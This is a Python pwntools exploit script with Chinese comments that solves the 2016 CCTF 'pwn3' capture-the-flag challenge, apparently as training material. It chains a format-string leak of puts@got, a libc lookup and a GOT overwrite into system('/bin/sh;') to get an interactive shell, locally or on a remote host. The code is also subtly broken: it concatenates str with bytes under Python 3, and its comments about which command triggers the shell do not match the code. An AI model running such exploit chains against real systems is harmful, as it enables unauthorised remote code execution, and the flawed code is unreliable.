#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
=============================================================================
漏洞名称: 2016-CCTF-pwn3 格式化字符串漏洞
=============================================================================

【漏洞概述】
- 目标程序: pwn3 (32位ELF)
- 漏洞类型: 格式化字符串漏洞 + GOT劫持
- 漏洞位置: FTP服务中的printf(file_content)
- 安全保护: Partial RELRO, No Canary, NX, No PIE

【漏洞原理】
程序模拟一个FTP服务器，用户可以通过put命令上传文件，get命令获取文件。
在get功能中，文件内容被直接传递给printf函数，导致格式化字符串漏洞。
利用这个漏洞可以泄露GOT表地址，修改GOT表实现函数劫持。

【利用步骤】
1. 绕过密码验证: 密码为'rxraclhm'(sysbdmin每个字符ASCII-1)
2. 泄露puts地址: 使用格式化字符串泄露puts@got
3. 确定libc版本: 使用LibcSearcher确定libc版本
4. 修改GOT表: 将puts@got修改为system地址
5. 触发利用: 上传文件名为'/bin/sh;'的文件，调用dir命令触发system

【关键偏移】
- 格式化字符串偏移: 7
- puts@got地址: 需要从ELF获取

=============================================================================
"""

from pwn import *
from LibcSearcher import LibcSearcher

# ============================================================================
# 环境配置
# ============================================================================
context.arch = 'i386'
context.os = 'linux'
# context.log_level = 'debug'

# ============================================================================
# 程序信息
# ============================================================================
binary_name = './pwn3'
pwn3 = ELF(binary_name)

# ============================================================================
# 连接函数
# ============================================================================
def get_connection(remote_mode=False, ip='111', port=111):
    """
    获取程序连接

    参数:
        remote_mode: 是否使用远程连接
        ip: 远程服务器IP
        port: 远程服务器端口

    返回:
        pwntools连接对象
    """
    if remote_mode:
        return remote(ip, port)
    else:
        return process(binary_name)

# ============================================================================
# 程序交互函数
# ============================================================================
def get_file(sh, name):
    """
    获取文件(触发格式化字符串漏洞)

    参数:
        sh: 连接对象
        name: 文件名

    功能:
        调用get命令获取文件，文件内容会被printf输出
        这是触发格式化字符串漏洞的关键点
    """
    sh.sendline('get')
    sh.recvuntil('enter the file name you want to get:')
    sh.sendline(name)
    data = sh.recv()
    return data

def put_file(sh, name, content):
    """
    上传文件(准备格式化字符串payload)

    参数:
        sh: 连接对象
        name: 文件名
        content: 文件内容(可包含格式化字符串)

    功能:
        调用put命令上传文件，内容会被存储在服务器中
        后续get时会触发printf(content)
    """
    sh.sendline('put')
    sh.recvuntil('please enter the name of the file you want to upload:')
    sh.sendline(name)
    sh.recvuntil('then, enter the content:')
    sh.sendline(content)

def show_dir(sh):
    """
    显示目录(触发puts函数)

    参数:
        sh: 连接对象

    功能:
        调用dir命令显示目录
        如果puts@got被修改为system，会触发system调用
    """
    sh.sendline('dir')

# ============================================================================
# 密码破解
# ============================================================================
def crack_password():
    """
    破解FTP密码

    返回:
        破解后的密码字符串

    原理:
        提示信息显示密码与'Rainism'相关
        通过分析发现密码是'sysbdmin'每个字符ASCII码减1
        'sysbdmin' -> 'r'(s-1) 'x'(y-1) 'r'(s-1) 'a'(b-1) 'c'(d-1) 'l'(m-1) 'h'(i-1) 'm'(n-1)
    """
    original = 'sysbdmin'
    password = ''
    for char in original:
        password += chr(ord(char) - 1)
    return password

# ============================================================================
# 利用函数
# ============================================================================
def exploit(sh):
    """
    主利用函数

    参数:
        sh: 连接对象

    返回:
        无，成功后进入交互模式

    利用流程:
        1. 绕过密码验证
        2. 泄露puts地址并确定libc版本
        3. 计算system地址
        4. 修改puts@got为system
        5. 触发system获取shell
    """

    # --------------------------------------------------------------------
    # 步骤1: 绕过密码验证
    # --------------------------------------------------------------------
    log.info("步骤1: 绕过密码验证")

    # 计算密码
    password = crack_password()
    log.info(f'破解密码: {password}')

    # 发送密码
    sh.recvuntil('Name (ftp.hacker.server:Rainism):')
    sh.sendline(password)

    # --------------------------------------------------------------------
    # 步骤2: 泄露puts地址
    # --------------------------------------------------------------------
    log.info("步骤2: 泄露puts地址")

    # 获取puts@got地址
    puts_got = pwn3.got['puts']
    log.success(f'puts@got地址: {hex(puts_got)}')

    # 构造泄露payload
    # %8$s: 使用偏移8的%s格式泄露字符串
    # p32(puts_got): puts@got地址作为参数
    payload_leak = '%8$s' + p32(puts_got)

    # 上传包含payload的文件
    put_file(sh, '1111', payload_leak)

    # 获取文件触发泄露
    puts_addr = u32(get_file(sh, '1111')[:4])
    log.success(f'泄露puts地址: {hex(puts_addr)}')

    # --------------------------------------------------------------------
    # 步骤3: 确定libc版本并计算system地址
    # --------------------------------------------------------------------
    log.info("步骤3: 确定libc版本并计算system地址")

    # 使用LibcSearcher确定libc版本
    libc = LibcSearcher("puts", puts_addr)
    system_offset = libc.dump('system')
    puts_offset = libc.dump('puts')

    # 计算system地址
    system_addr = puts_addr - puts_offset + system_offset
    log.success(f'计算system地址: {hex(system_addr)}')

    # --------------------------------------------------------------------
    # 步骤4: 修改puts@got为system
    # --------------------------------------------------------------------
    log.info("步骤4: 修改puts@got为system")

    # 使用fmtstr_payload自动构造格式化字符串payload
    # 参数说明:
    #   7: 格式化字符串在栈上的偏移
    #   {puts_got: system_addr}: 将puts_got地址处的值修改为system_addr
    payload_modify = fmtstr_payload(7, {puts_got: system_addr})

    # 上传payload，文件名设为'/bin/sh;'
    # 这样当puts被调用时，参数会是'/bin/sh;'
    # system('/bin/sh;')会执行shell
    put_file(sh, '/bin/sh;', payload_modify)

    # --------------------------------------------------------------------
    # 步骤5: 触发利用
    # --------------------------------------------------------------------
    log.info("步骤5: 触发利用")

    # 调用get命令，触发puts('/bin/sh;')
    # 由于puts@got已被修改为system，实际执行system('/bin/sh;')
    sh.recvuntil('ftp>')
    sh.sendline('get')
    sh.recvuntil('enter the file name you want to get:')
    sh.sendline('/bin/sh;')

    # 进入交互模式
    log.success('成功获取shell!')
    show_dir(sh)
    sh.interactive()

# ============================================================================
# 主函数
# ============================================================================
if __name__ == '__main__':
    import argparse
    parser = argparse.ArgumentParser(description='2016-CCTF-pwn3格式化字符串漏洞利用')
    parser.add_argument('--remote', '-r', action='store_true', help='使用远程连接')
    parser.add_argument('--ip', default='111', help='远程服务器IP')
    parser.add_argument('--port', type=int, default=111, help='远程服务器端口')
    args = parser.parse_args()

    sh = get_connection(args.remote, args.ip, args.port)
    exploit(sh)